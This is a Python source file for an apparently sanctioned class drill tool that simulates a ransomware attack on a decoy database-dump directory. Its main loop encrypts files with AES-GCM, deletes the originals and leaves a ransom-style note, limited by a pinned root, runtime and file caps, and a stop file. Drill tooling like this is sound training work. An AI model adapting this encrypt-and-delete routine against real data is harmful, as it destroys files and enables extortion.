"""dbdump-shred-lite — sanctioned decoy-only db-dump attacker (drill, S1-db).

Same safety envelope as CryptLock-Lite (tools/cryptlock_lite.py), pinned to
the db-01 watched tree /srv/dbdumps instead of /srv/pubfiles. Mirrors the
E-20 lesson: an attack on the db watched tree must not silently break the
backup chain. Deliberately absent: persistence, C2/network, lateral movement,
anti-analysis. The drill key is written to key-evidence.json inside the tree
purely so the drill harness can assert round-trip decryptability afterwards;
it is deleted with the drill artifacts during restoration.
"""
import argparse
import base64
import json
import os
from pathlib import Path
import time

from cryptography.hazmat.primitives.ciphers.aead import AESGCM

ALLOWED_ROOT = Path("/srv/dbdumps")
MAX_RUNTIME_S = 30.0
MAX_FILES = 500
SUFFIX = ".shredded"
NOTE_NAME = "README_DBDRILL.txt"
KEY_EVIDENCE_NAME = "key-evidence.json"
BANNER = "SANCTIONED CLASS-PROJECT DEMO STRAIN (dbdump-shred-lite, decoy-only)"
RANSOM_NOTE = (
    f"{BANNER}\n"
    "This directory was attacked during an authorized Network Security (ET234302) drill.\n"
    "Scope is pinned to /srv/dbdumps. Restore from the immutable backup copy.\n"
)


def _within(path: Path, root: Path) -> bool:
    try:
        path.resolve().relative_to(root.resolve())
        return True
    except ValueError:
        return False


def _stop_triggered(stop_file: Path | None, target: Path) -> bool:
    if (target / "STOP").exists():
        return True
    return stop_file is not None and stop_file.exists()


def _iter_candidates(target: Path, root: Path):
    for dirpath, dirnames, filenames in os.walk(target, followlinks=False):
        current = Path(dirpath)
        dirnames[:] = sorted(
            d for d in dirnames
            if not (current / d).is_symlink() and _within(current / d, root)
        )
        for name in sorted(filenames):
            if name in {NOTE_NAME, KEY_EVIDENCE_NAME, "STOP"} or name.endswith(SUFFIX):
                continue
            candidate = current / name
            if candidate.is_symlink() or not candidate.is_file():
                continue
            if not _within(candidate, root):
                continue
            yield candidate


def run(
    target: Path = ALLOWED_ROOT,
    *,
    allowed_root: Path = ALLOWED_ROOT,
    stop_file: Path | None = None,
    max_runtime_s: float = MAX_RUNTIME_S,
    max_files: int = MAX_FILES,
    clock=time.monotonic,
) -> dict:
    """Encrypt regular files inside allowed_root using AES-256-GCM."""
    target_path = Path(target)
    root_path = Path(allowed_root)
    if not _within(target_path, root_path):
        raise ValueError(f"Refusing target outside ALLOWED_ROOT ({root_path}): {target_path}")
    if not target_path.is_dir():
        raise FileNotFoundError(f"Decoy directory does not exist: {target_path}")
    if _stop_triggered(stop_file, target_path):
        return {"encrypted": 0, "reason": "stop-file", "target": str(target_path)}

    print(f"[dbdump_shred_lite] {BANNER} target={target_path}", flush=True)
    key = AESGCM.generate_key(bit_length=256)
    cipher = AESGCM(key)
    start = clock()
    encrypted = 0
    reason = "completed"

    for path in _iter_candidates(target_path, root_path):
        if _stop_triggered(stop_file, target_path):
            reason = "stop-file"
            break
        if clock() - start >= max_runtime_s:
            reason = "runtime-cap"
            break
        if encrypted >= max_files:
            reason = "file-count-cap"
            break

        plaintext = path.read_bytes()
        nonce = os.urandom(12)
        ciphertext = cipher.encrypt(nonce, plaintext, None)
        out = path.with_name(path.name + SUFFIX)
        out.write_bytes(nonce + ciphertext)
        path.unlink()
        encrypted += 1

    if encrypted > 0:
        (target_path / NOTE_NAME).write_text(RANSOM_NOTE, encoding="utf-8")
        (target_path / KEY_EVIDENCE_NAME).write_text(
            json.dumps({"drill_key_b64": base64.b64encode(key).decode("ascii")}),
            encoding="utf-8",
        )

    print(f"[dbdump_shred_lite] finished encrypted={encrypted} reason={reason}", flush=True)
    return {"encrypted": encrypted, "reason": reason, "target": str(target_path)}


def main():
    parser = argparse.ArgumentParser(description=BANNER)
    parser.add_argument("--target", type=Path, default=ALLOWED_ROOT)
    parser.add_argument("--stop-file", type=Path, default=ALLOWED_ROOT / "STOP")
    parser.add_argument("--max-runtime-s", type=float, default=MAX_RUNTIME_S)
    parser.add_argument("--max-files", type=int, default=MAX_FILES)
    args = parser.parse_args()
    run(
        target=args.target,
        allowed_root=ALLOWED_ROOT,
        stop_file=args.stop_file,
        max_runtime_s=min(args.max_runtime_s, MAX_RUNTIME_S),
        max_files=min(args.max_files, MAX_FILES),
    )


if __name__ == "__main__":
    main()
